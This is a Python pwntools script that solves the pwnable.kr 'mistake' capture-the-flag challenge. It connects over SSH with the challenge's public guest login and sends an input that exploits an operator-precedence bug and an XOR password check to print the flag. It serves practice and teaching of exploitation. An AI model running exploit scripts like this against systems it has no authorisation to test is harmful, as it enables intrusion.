from pwn import *


def main():
    server = ssh(user="mistake", host="pwnable.kr", port=2222, password="guest")
    if not server.connected():
        return

    proc = server.process(executable="./mistake")

    # The priority of operator< is higher than operator=
    # Thus, `fd` is always 0, and we can control `pw_buf`
    payload = "A" * 10
    # The data for `pw_buf2`
    payload += chr(ord("A") ^ 1) * 10
    payload = payload.encode("ascii")

    proc.send(payload)

    # The target program will sleep for a while
    # i.e., sleep(time(0)%20)
    print("Waiting at most 20 s ...")

    lines = proc.recvall().strip().split(b"\n")
    flag = lines[-1]
    print(flag)

    server.close()


if __name__ == "__main__":
    main()
